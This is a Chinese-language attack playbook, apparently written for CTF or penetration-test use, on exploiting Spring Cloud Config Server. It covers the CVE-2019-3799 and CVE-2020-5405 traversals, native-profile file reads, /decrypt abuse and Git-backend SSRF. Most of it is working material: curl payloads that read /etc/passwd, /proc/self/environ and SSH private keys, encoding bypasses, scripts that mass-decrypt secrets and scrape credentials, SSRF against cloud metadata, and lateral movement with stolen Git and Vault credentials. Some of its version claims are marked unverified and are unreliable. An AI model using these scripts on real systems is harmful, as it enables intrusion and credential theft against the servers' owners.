---
title: Spring Cloud Config Server 目录穿越与凭据泄露
categories: ["web"]
topics: ["Spring Cloud Config Server", "目录穿越", "native profile 任意文件读", "encrypt/decrypt 端点", "Git/HTTP 后端 SSRF"]
signals: ["spring.cloud.config", "/encrypt", "/decrypt", "{name}/{profile}/{label}", "CVE-2019-3799", "CVE-2020-5405"]
load_when: 目标出现 Spring Cloud Config Server 特征路径（`/{app}/{profile}/{label}`、`/encrypt`、`/actuator/env` 含 `spring.cloud.config.server`）时
---

# Spring Cloud Config Server 目录穿越与凭据泄露

> **适用版本**：spring-cloud-config-server 2.0.x–2.2.x（CVE-2019-3799 修于 2.1.2/2.0.4）；2.1.x–2.2.5（CVE-2020-5405 修于 2.2.6，含 2.2.x/2.1.x 分支）
> **最后更新**：2026-12-06
> **覆盖**：`/{name}/{profile}/{label}/..%2f` 目录穿越、native profile 任意文件读取、`/encrypt` `/decrypt` 加解密端点滥用、Git/HTTP 后端 SSRF 与凭据泄露
> **参考**：Spring Cloud Config 官方文档、Spring Security Advisories、NVD、GitHub Issues

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`GET /application/default` 返回 JSON 且含 `propertySources`，或返回 `{"name":"application","profiles":["default"],"label":null,"version":null,"state":null}` 形态的骨架 —— 这是 Config Server 的 `EnvironmentController` 特征。

5 分钟命令清单：

```bash
# 1. 基础端点形态
curl -sS -D - http://TARGET/application/default | head -40
curl -sS http://TARGET/application/default/master -w '\n%{http_code}\n'
curl -sS http://TARGET/app/default/dev -w '\n%{http_code}\n'

# 2. 已知端点枚举
for p in "/application/default" "/application/dev/master" "/encrypt/status" "/actuator/env" \
         "/actuator/health" "/actuator/info" "/{app}/{profile}"; do
  curl -sS -o /dev/null -w "$p -> %{http_code}\n" "http://TARGET$p"
done

# 3. 后端类型判定（native = 本地文件；git = 远程仓库）
curl -sS http://TARGET/application/default | grep -Eo '"(version|state|label)":[^,}]*' | head

# 4. 加密端点探测
curl -sS -X POST http://TARGET/encrypt -H 'Content-Type: text/plain' -d 'test' -w '\n%{http_code}\n'
curl -sS http://TARGET/encrypt/status -w '\n%{http_code}\n'
```

| 现象 | 推断 |
| --- | --- |
| `/application/default` 返回 `propertySources` 数组 | native 或 git 后端正常，可读配置 |
| 同路径返回 `{"name":..., "state":null}` 无 `propertySources` | 配置不存在或 label 不匹配，需枚举 name/profile/label |
| `POST /encrypt` 返回 `{cipher}` 串 | 加密端点开启（无 keystore 时会用默认密钥，可解密全局密文） |
| `POST /decrypt` 直接回明文 | 加密端点裸奔，可解密配置文件中的 `{cipher}` 值 |
| `GET /..%2f..%2fetc%2fpasswd` 返回文件内容 | 命中 CVE-2019-3799 / 2020-5405 目录穿越 |
| `/actuator/env` 含 `spring.cloud.config.server.git.uri` | 泄露 Git 仓库地址，可能带 `username`/`password` |
| 响应含 `http://127.0.0.1` 或内网地址 | Git/HTTP 后端被指向内网，SSRF 面 |

补充判定：Config Server 默认 root 路径是 `/{name}/{profile}[/{label}]`，`name` 可为 `application`（全局默认），`label` 默认 `master`（Boot 2.4+ 为 `main`）。若响应头含 `X-Application-Context: configserver`（旧版 Boot）可直接确认。

## 核心知识点

### 1. CVE-2019-3799：`/{name}/{profile}/{label}` 目录穿越

**机理**：`EnvironmentController` 把 `name`、`profile`、`label` 三个 path variable 直接拼进 `Resource` 的定位路径（native 后端拼文件系统路径，git 后端拼仓库内路径），未对 `..` 做归一化校验。当 `spring.cloud.config.server.native.search-locations` 指向本地目录时，攻击者用 `..%2f` 构造上跳。

**典型请求**：

```bash
# native 后端：跳出 search-locations 目录
curl -sS --path-as-is "http://TARGET/application/default/..%2f..%2f..%2f..%2fetc%2fpasswd"
curl -sS --path-as-is "http://TARGET/application/..%2f..%2f..%2f..%2fetc%2fpasswd/default"
curl -sS --path-as-is "http://TARGET/..%2f..%2f..%2fetc%2fpasswd/default/master"
```

**修复版本**：spring-cloud-config 2.1.2 / 2.0.4（需核实 1.x 是否受影响，官方 advisory 指 2.1.x < 2.1.2、2.0.x < 2.0.4）。

**利用前提**：native 后端；Tomcat 未在容器层归一化 `..%2f`（`--path-as-is` 或 `%252f` 双重编码）。

### 2. CVE-2020-5405：label 段目录穿越（修复不彻底）

**机理**：CVE-2019-3799 修复只处理了部分段，2020-5405 指 **`label` 参数** 仍可穿越，且 git 后端下会读取工作目录外的文件。payload 形态：

```bash
curl -sS --path-as-is "http://TARGET/application/default/..%2f..%2f..%2f..%2f..%2fetc%2fpasswd"
curl -sS --path-as-is "http://TARGET/application/default/a/..%2f..%2f..%2f..%2fetc%2fpasswd"
curl -sS --path-as-is "http://TARGET/application/default/..%252f..%252fetc%252fpasswd"
```

**修复版本**：spring-cloud-config 2.2.6（2.2.x 分支）、2.1.8（需核实）、2.0.x 已 EOL。

**与 2019-3799 的差异**：3799 偏 `name`/`profile` 段，5405 偏 `label` 段与二次编码；实测中两者常需一起试，因为打补丁的应用可能只修了一段。

### 3. native profile 读取任意文件

`spring.cloud.config.server.native.search-locations` 常见值：

```yaml
spring:
  profiles:
    active: native
  cloud:
    config:
      server:
        native:
          search-locations: file:/opt/config/,classpath:/config/
```

当 search-locations 为 `file:/` 或含 `..` 时，等价于整机文件可读。更常见的是 **默认回退**：未显式配置 search-locations 时，native 后端默认搜索 `classpath:/,classpath:/config,file:./,file:./config`，即 **当前工作目录** 可读 —— 可读 `application.yml`、`.git/config`、启动脚本。

读文件的目标清单（按价值排序）：

```bash
/etc/passwd                                  # 确认穿越成功
/proc/self/environ                           # 环境变量，常含 DB 密码/FLAG
/proc/self/cmdline                           # 启动命令与 -D 参数
./application.yml, ./bootstrap.yml           # 应用自身配置
./.git/config                                # Git 远端与凭据
/root/.ssh/id_rsa                            # 私钥
/opt/config/application-prod.yml             # 生产配置
```

### 4. `/encrypt` 与 `/decrypt` 端点

Config Server 若配置了 keystore，`/encrypt` 用 **对称密钥或 RSA 公钥** 加密，`/decrypt` 用对应私钥解密。风险点：

- **默认无 keystore 时的对称密钥**：`spring.cloud.config.server.encrypt.key` 未设时，旧版会用 `{cipher}` 前缀的固定/弱密钥，密文可离线解（需核实具体版本行为）；
- **`/decrypt` 裸奔**：直接把配置文件里所有 `{cipher}xxx` 值丢给 `/decrypt`，得到明文 DB 密码、第三方 token；
- **`/encrypt` 作为 oracle**：若同一密钥也用于其他系统（如会话 cookie 加密），可构造选择明文攻击；
- **`/encrypt/status`**：返回 `{"status":"OK"}` 表示密钥已就绪，可确认端点开启。

```bash
# 解密所有密文
grep -o '{cipher}[A-Za-z0-9+/=]*' config.json | sed 's/{cipher}//' | while read c; do
  printf "%s -> " "$c"
  curl -sS -X POST http://TARGET/decrypt -H 'Content-Type: text/plain' --data-raw "$c"
  echo
done
```

### 5. Git/HTTP 后端 SSRF 与凭据泄露

Config Server 的 `spring.cloud.config.server.git.uri` 支持 `http(s)://`、`ssh://`、`file://`。其拉取行为会向任意 URI 发起请求：

- **SSRF**：把 `uri` 指向 `http://169.254.169.254/latest/meta-data/`（云元数据）或内网 `http://127.0.0.1:8080/actuator/env`，若响应被当作配置解析失败，错误信息可能带出内容；
- **凭据泄露**：`/actuator/env` 泄 `spring.cloud.config.server.git.username/password`；`.git/config` 泄 `https://user:token@host/repo`；
- **`file://` 本地仓库**：`uri: file:///` 配合 label 穿越可读任意 git 仓库，进而读历史提交（可能含已删除的密钥）；
- **`search-paths` 注入**：`label` 可控时，`..` 可跳出仓库根。

检测命令：

```bash
curl -sS http://TARGET/actuator/env | grep -Eo 'spring\.cloud\.config\.server\.[^"]*'
curl -sS --path-as-is "http://TARGET/application/default/..%2f..%2f.git%2fconfig"
curl -sS "http://TARGET/application/default/master" -o /dev/null -w '%{time_total}\n'   # 计时盲 SSRF
```

### 6. 攻击面汇总表

| 端点 / 参数 | 风险 | 前置条件 |
| --- | --- | --- |
| `/{name}/{profile}/{label}` | 目录穿越读文件 | native 后端，未打补丁 |
| `/encrypt` | 加密 oracle / 密钥泄露 | 端点开启且鉴权缺失 |
| `/decrypt` | 明文还原 | 端点开启且鉴权缺失 |
| `/actuator/env` | 配置泄露（含 git 凭据） | actuator 暴露 |
| `label` 参数 | 二次穿越 / SSRF 路径注入 | git 后端 |
| `search-paths` | 仓库内越权读 | 可控配置 |

## 攻击链与解题流程

### Step 1 确认 Config Server 与后端类型

**目的**：判断是 native（本地文件）还是 git（远程仓库），决定后续 payload 形态。
**命令**：

```bash
curl -sS -D - http://TARGET/application/default | head -30
curl -sS http://TARGET/application/default -s | python3 -m json.tool 2>/dev/null | head -40
curl -sS http://TARGET/actuator/env 2>/dev/null | grep -Eo '"(spring\.cloud\.config[^"]*)"'
```

**前提**：目标 HTTP 可达。
**失败分支**：`/application/default` 404 -> 换 `name`（`app`、服务名）、换 profile（`dev`、`prod`、`test`）、换 label（`main`、`master`）；仍 404 -> 该端口不是 Config Server，扫其他端口或看是否在 gateway 后面。

### Step 2 目录穿越读文件

**目的**：确认 CVE-2019-3799 / 2020-5405 可用，并读出关键文件。
**命令**：

```bash
# 三种穿越位置 + 两种编码，共 6 发
base="http://TARGET"
for u in \
  "/application/default/..%2f..%2f..%2f..%2fetc%2fpasswd" \
  "/application/..%2f..%2f..%2f..%2fetc%2fpasswd/default" \
  "/..%2f..%2f..%2fetc%2fpasswd/default/master" \
  "/application/default/..%252f..%252f..%252f..%252fetc%252fpasswd" \
  "/application/default/..%5c..%5c..%5cetc%5cpasswd"; do
  printf "%-70s %s\n" "$u" "$(curl -sS --path-as-is -o /tmp/r -w '%{http_code} %{size_download}' "$base$u")"
  head -c 60 /tmp/r; echo
done
```

**前提**：native 后端 或 git 后端工作目录可穿越。
**失败分支**：全 400（Spring 的 `UrlPathHelper` 拒绝）-> 改双重编码、`;` 矩阵参数（`/application/default/..;/..;/etc/passwd`）、超长 `..%2f` 前缀；全 404 -> 该段被修复，转 Step 3。

### Step 3 读 `/proc` 与环境变量

**目的**：绕过「读不到配置文件」的困境，从进程视角拿密钥。
**命令**：

```bash
for f in "proc%2fself%2fenviron" "proc%2fself%2fcmdline" "proc%2fself%2fmountinfo"; do
  echo "== $f =="
  curl -sS --path-as-is "http://TARGET/application/default/..%2f..%2f..%2f..%2f$f" | tr '\0' '\n' | head -20
done
```

**前提**：容器内 `/proc` 可读（绝大多数情况可读）。
**失败分支**：`environ` 被清空 -> 读 `cmdline` 找 `-Dspring.cloud.config...`、读 `application.yml` 找 `encrypt.key`。

### Step 4 解密配置中的 `{cipher}`

**目的**：把可读配置里的密文还原为明文凭据。
**命令**：

```bash
curl -sS http://TARGET/application/default -o env.json
python3 - <<'PY'
import json, re, requests, sys
d = json.load(open("env.json"))
c = []
for ps in d.get("propertySources", []):
    for k, v in (ps.get("source") or {}).items():
        if isinstance(v, str) and v.startswith("{cipher}"):
            c.append((k, v[len("{cipher}"):]))
for k, ct in c:
    r = requests.post("http://TARGET/decrypt", data=ct.encode(),
                      headers={"Content-Type": "text/plain"}, timeout=6)
    print(f"{k} = {r.text}  [{r.status_code}]")
PY
```

**前提**：`/decrypt` 端点开启且无鉴权。
**失败分支**：`/decrypt` 返回 404 -> 端点未开（`spring.cloud.config.server.encrypt.enabled=false`），转为离线爆破对称密钥或从 `/actuator/env` 找 `encrypt.key`。

### Step 5 凭据横向与 SSRF 验证

**目的**：用泄露的 Git 凭据/DB 密码横向，或用 URI 参数打内网。
**命令**：

```bash
# 从 env 提取 git 凭据
curl -sS http://TARGET/actuator/env | python3 -c "
import json,sys,re
d=json.load(sys.stdin)
def walk(o,p=''):
    if isinstance(o,dict):
        for k,v in o.items(): walk(v,p+'/'+k)
    elif isinstance(o,list):
        for i,v in enumerate(o): walk(v,p+f'[{i}]')
    elif o and re.search(r'git|password|uri|key',p,re.I): print(p,'=',o)
walk(d)" | head -30

# 用泄露凭据拉仓库
git clone https://user:token@git.example.com/org/config-repo.git

# SSRF 计时 / 带外
time curl -sS --path-as-is "http://TARGET/application/default/..%2f..%2f.git%2fconfig"
```

**前提**：泄露凭据有效；Git 服务可达。
**失败分支**：凭据只读且仓库无价值 -> 从仓库历史 `git log -p --all` 找已删除的密钥；SSRF 无回显 -> 用 DNSLog 走 out-of-band。

## 常见变体与绕过

1. **编码变体**：`..%2f`（单次）、`..%252f`（双重）、`..%5c`（Windows 反斜杠）、`%2e%2e%2f`、`..%c0%af`（非法 UTF-8，部分容器接受）。
2. **路径段位置**：`name` 段、`profile` 段、`label` 段都可以注入，且不同补丁修复不同段，务必三段全试。
3. **`;` 矩阵参数绕过**：`/application/default/..;/..;/etc/passwd`，Tomcat 在 `PathParameterHttpServletRequest` 下会忽略 `;` 后内容。
4. **native 后端默认路径**：未配 `search-locations` 时默认 `file:./`，等价于 Config Server 工作目录可读，先试 `./application.yml`。
5. **`spring.cloud.config.server.git.search-paths` 注入**：label/`search-paths` 可控时，`*` 通配符可拉全仓库所有文件（不止 profile 匹配的）。
6. **Composite 后端**：同时配 native + git 时，`spring.cloud.config.server.composite[0].type=native` 优先，两条路径都可打。
7. **`/{name}/{profile}/{label}` 与 `/actuator/env` 组合**：env 里可能直接有 `encrypt.key`，拿到后本地解密 `{cipher}`，无需 `/decrypt` 端点。
8. **Vault 后端**：`spring.cloud.config.server.vault.*` 泄露 `VAULT_TOKEN`，可直接读 Vault 所有 secret（属高危横向）。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | >= 7.86 | `--path-as-is` 保原始路径 |
| python3 + requests | >= 2.28 | 批量穿越 + 解密 |
| ffuf / feroxbuster | 最新 | name/profile/label 枚举 |
| dnslog / interactsh | — | SSRF 带外验证 |
| git | >= 2.40 | 拉泄露的配置仓库 |

### 模板 A：Config Server 全量探测

```python
#!/usr/bin/env python3
# 用法: python3 cfgscan.py http://target
import sys, requests, json
B = sys.argv[1].rstrip("/")
s = requests.Session()
s.headers["User-Agent"] = "cfg-scan/1.0"
NAMES = ["application", "app", "configserver", "gateway", "service-a"]
PROFILES = ["default", "dev", "prod", "test", "native"]
LABELS = ["master", "main", "dev"]
ok = []
for n in NAMES:
    for p in PROFILES:
        for l in LABELS:
            u = f"{B}/{n}/{p}/{l}"
            try:
                r = s.get(u, timeout=4)
            except Exception:
                continue
            if r.status_code == 200 and "propertySources" in r.text:
                ok.append(u)
                print(f"[HIT] {u}  keys={len(r.text)}")
for t in ["/encrypt/status", "/actuator/env", "/actuator/health"]:
    r = s.get(B + t, timeout=4)
    print(f"{r.status_code:3d} {t}")
json.dump(ok, open("cfg_hits.json", "w"), indent=2)
```

### 模板 B：目录穿越字典批量打

```bash
#!/usr/bin/env bash
# 用法: ./trav.sh http://target
set -u
B="${1%/}"
FILES=("etc/passwd" "proc/self/environ" "proc/self/cmdline"
       "application.yml" "bootstrap.yml" ".git/config" "root/.ssh/id_rsa")
SEGS=("application/default/%s" "application/%s/default" "%s/default/master")
for f in "${FILES[@]}"; do
  enc=$(printf '%s' "$f" | sed 's#/#%2f#g')
  up="..%2f..%2f..%2f..%2f"
  for tpl in "${SEGS[@]}"; do
    url="$B/$(printf "$tpl" "$up$enc")"
    code=$(curl -sS --path-as-is -o /tmp/t.out -w '%{http_code}' "$url")
    size=$(wc -c < /tmp/t.out)
    if [ "$code" = "200" ] && [ "$size" -gt 20 ]; then
      echo "[HIT] $url  ($size B)"; head -c 100 /tmp/t.out; echo
    fi
  done
done
```

### 模板 C：`{cipher}` 批量解密

```python
#!/usr/bin/env python3
# 用法: python3 decrypt_all.py http://target env.json
import sys, json, requests
B, F = sys.argv[1].rstrip("/"), sys.argv[2]
d = json.load(open(F))
targets = []
for ps in d.get("propertySources", []):
    for k, v in (ps.get("source") or {}).items():
        if isinstance(v, str) and v.startswith("{cipher}"):
            targets.append((k, v[len("{cipher}"):]))
print(f"[*] {len(targets)} cipher values")
for k, ct in targets:
    r = requests.post(B + "/decrypt", data=ct.encode(),
                      headers={"Content-Type": "text/plain"}, timeout=6)
    print(f"{k} = {r.text.strip()}  [{r.status_code}]")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只试 `name` 段穿越 | 2019-3799 已修但 2020-5405 仍可 | 三段（name/profile/label）各构造一次 payload |
| 不用 `--path-as-is` | curl 自动归一化 `..%2f`，返回 404 误判不可用 | 加 `--path-as-is`，且用 `%252f` 双重编码对比 |
| 误判后端类型 | native 后端才易读本地文件，git 后端只能读仓库内 | 看 `/actuator/env` 的 `spring.cloud.config.server.git.uri` 是否存在 |
| 把 404 当「不存在」 | label 不匹配也返回 404/空壳 | 换 `main`/`master`/`dev`，Boot 2.4+ 默认 `main` |
| 忽略默认 search-locations | 未配置时默认 `file:./`，等价工作目录可读 | 直接试 `./application.yml`，看是否 200 |
| `/decrypt` 返回 401 就放弃 | 可能只是需要 Basic 认证，默认 `user`/`password` | `curl -u user:password -X POST /decrypt` |
| SSRF 无回显即判失败 | Config Server 拉取失败会静默 | 用 DNSLog 域名做 `uri`，观察 OOB 请求；或计时对比 |

## 进阶方向

- **Vault 后端横向**：`spring.cloud.config.server.vault.token` 泄露后可读全部 secret，Vault 的 `sys/leases` 还能列租约。
- **Git 历史挖掘**：`git log --all -p | grep -i 'password\|secret\|key'`，历史提交常含未轮换的密钥。
- **`/encrypt` 选择明文攻击**：若密钥与会话签名共用，可构造 `{cipher}` 伪造 cookie；需要确认密钥复用（多数情况「需核实」）。
- **Composite 后端优先序**：`composite[0]` 为 native 时可读本地，`composite[1]` 为 git 时读仓库，攻击面翻倍。
- **Config Server 与 Eureka/Consul 组合**：`/actuator/env` 泄露注册中心地址，横向到服务发现，再打其他服务的 actuator。
- **路径穿越的 WAF 绕过**：`..%2f` 被拦时用 `..%5c`、`....//`、`..%c0%af`；Tomcat 的 `allowBackslash` 与 `encodedSolidusHandling` 配置会影响结果（需按目标实测）。
- **CVE-2019-3799 的补丁差分**：拉 2.1.1 与 2.1.2 的 `EnvironmentController` 做 diff，自造未覆盖段位的变体（CTF 出题常用）。

## 参考来源

1. Spring Cloud Config 官方文档 — Server — https://docs.spring.io/spring-cloud-config/docs/current/reference/html/（访问于 2026-12-06）
2. NVD — CVE-2019-3799 — https://nvd.nist.gov/vuln/detail/CVE-2019-3799（访问于 2026-12-06）
3. NVD — CVE-2020-5405 — https://nvd.nist.gov/vuln/detail/CVE-2020-5405（访问于 2026-12-06）
4. Spring Cloud Config Releases — https://github.com/spring-cloud/spring-cloud-config/releases（访问于 2026-12-06）
5. Spring Blog — Spring Cloud Config 安全公告汇总 — https://spring.io/blog（访问于 2026-12-06）
6. Spring Cloud Config — Encryption and Decryption — https://docs.spring.io/spring-cloud-config/docs/current/reference/html/#_encryption_and_decryption（访问于 2026-12-06）
7. GitHub Advisory — GHSA for spring-cloud-config path traversal — https://github.com/advisories（访问于 2026-12-06）
8. Spring Cloud Config — Git Backend — https://docs.spring.io/spring-cloud-config/docs/current/reference/html/#_git_backend（访问于 2026-12-06）
9. OWASP — Path Traversal — https://owasp.org/www-community/attacks/Path_Traversal（访问于 2026-12-06）
